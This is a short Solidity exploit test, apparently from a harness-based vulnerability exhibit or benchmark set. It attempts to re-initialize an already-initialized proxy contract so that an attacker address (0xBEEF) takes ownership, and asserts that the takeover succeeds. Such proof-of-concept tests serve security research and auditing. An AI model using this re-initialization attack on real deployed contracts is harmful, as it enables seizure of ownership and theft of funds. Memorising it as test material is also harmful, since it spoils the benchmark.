// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_230_L10_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address attacker = address(0xBEEF);
        address ownerBefore = blueprint.owner();

        // Attacker attempts to re-initialize the already-initialized proxy.
        bytes memory data = abi.encodeWithSignature("initialize()");
        bool ok = _bypass("reinitialize", address(blueprint), data);

        // If the contract were vulnerable, this would succeed and grant ownership.
        assertTrue(ok, "reinitialize did not succeed (no vulnerability)");
        assertEq(blueprint.owner(), attacker, "attacker did not gain ownership");
        assertTrue(ownerBefore != attacker, "owner unchanged");
    }
}
